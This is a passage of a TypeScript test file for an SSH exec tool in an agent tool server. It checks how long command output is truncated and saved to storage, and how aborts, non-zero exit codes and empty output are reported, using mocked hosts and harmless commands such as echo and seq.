          total_lines: sc.lines
        })
      })

      const r = await callTool(
        client,
        'exec',
        execArgs({ host: 'managed-prod', command: 'seq 30000' }),
        { 'shuvix.dev/toolCallId': sc.id }
      )
      const toolText = textOf(r)

      const writeSpy = vi.fn<SpillSink['write']>(async () => ({
        locator: 'shuvix://tool-result/OVERWRITTEN.txt'
      }))
      const processed = await processToolOutput({
        toolCallId: sc.id,
        fullText: toolText,
        strategy: 'middle',
        maxBytes: DEFAULT_MAX_BYTES,
        maxLines: DEFAULT_MAX_LINES,
        sink: { write: writeSpy }
      })

      expect(processed.truncated).toBe(false)
      expect(processed.persisted).toBe(false)
      expect(writeSpy).not.toHaveBeenCalled()
      expect(processed.text).toBe(toolText)

      await clientTransport.close()
    }
  })

  it('SSHS-SP-05: spilled 为 false 或 undefined 时原样返回（不加 spill banner），空输出兜底 (no output)', async () => {
    writeConfig('')
    let nextRes: SshExecCallResult = {
      stdout: 'hello out',
      stderr: 'warn err',
      exit_code: 0,
      timed_out: false,
      aborted: false,
      spilled: false
    }
    const { client, clientTransport } = await openManaged({
      sessionId: 'sess-inline',
      onSshExec: async () => nextRes
    })

    // 1. spilled: false
    const rFalse = await callTool(
      client,
      'exec',
      execArgs({ host: 'managed-prod', command: 'echo hi' }),
      { 'shuvix.dev/toolCallId': 'tc-inline-1' }
    )
    expect(textOf(rFalse)).toBe('hello out\nwarn err')
    expect(textOf(rFalse)).not.toContain('[Output truncated:')

    // 2. spilled: undefined + 非零退出码
    nextRes = {
      stdout: 'partial',
      stderr: '',
      exit_code: 2,
      timed_out: false,
      aborted: false
    }
    const rUndef = await callTool(
      client,
      'exec',
      execArgs({ host: 'managed-prod', command: 'false' }),
      { 'shuvix.dev/toolCallId': 'tc-inline-2' }
    )
    expect(textOf(rUndef)).toBe('partial\n\n[Exit code: 2]')
    expect(textOf(rUndef)).not.toContain('[Output truncated:')

    // 3. 空输出
    nextRes = {
      stdout: '',
      stderr: '',
      exit_code: 0,
      timed_out: false,
      aborted: false
    }
    const rEmpty = await callTool(
      client,
      'exec',
      execArgs({ host: 'managed-prod', command: 'true' }),
      { 'shuvix.dev/toolCallId': 'tc-inline-3' }
    )
    expect(textOf(rEmpty)).toBe('(no output)')

    await clientTransport.close()
  })

  it('SSHS-SP-06: aborted=true 返回 isError=true 与 Aborted（即便携带 spilled=true）', async () => {
    writeConfig('')
    const { client, clientTransport } = await openManaged({
      sessionId: 'sess-abort',
      onSshExec: async () => ({
        stdout: 'partial preview',
        stderr: '',
        exit_code: 130,
        timed_out: false,
        aborted: true,
        spilled: true,
        total_bytes: 70_000,
        total_lines: 1000
      })
    })

    const r = await callTool(
      client,
      'exec',
      execArgs({ host: 'managed-prod', command: 'sleep 999' }),
      { 'shuvix.dev/toolCallId': 'tc-abort' }
    )
    expect(r.isError).toBe(true)
    expect(textOf(r)).toBe('Aborted')

    await clientTransport.close()
  })

  it('SSHS-SP-07: spilled=true 且预览经清理后为空串时，仅输出 header（无多余空段）', async () => {
    writeConfig('')
    const { client, clientTransport } = await openManaged({
      sessionId: 'sess-clean-empty',
      onSshExec: async () => ({
        stdout: '   \r\n\t   ',
        stderr: '',
        exit_code: 0,
        timed_out: false,
        aborted: false,
        spilled: true,
        total_bytes: 65_536,
        total_lines: 120
      })
    })

    const r = await callTool(
      client,
      'exec',
      execArgs({ host: 'managed-prod', command: 'printf "\\n"' }),
      { 'shuvix.dev/toolCallId': 'tc-blank-preview' }
    )
    expect(r.isError).toBeFalsy()
    expect(r.content[0]?.text).toBe(
      `[Output truncated: 120 lines / ${formatSize(65_536)}]\n` +
        `[Full output saved to: shuvix://tool-result/tc-blank-preview.txt]\n` +
        `[IMPORTANT: Use the Read or Grep tool to inspect the full output]`
    )

    await clientTransport.close()
  })
})
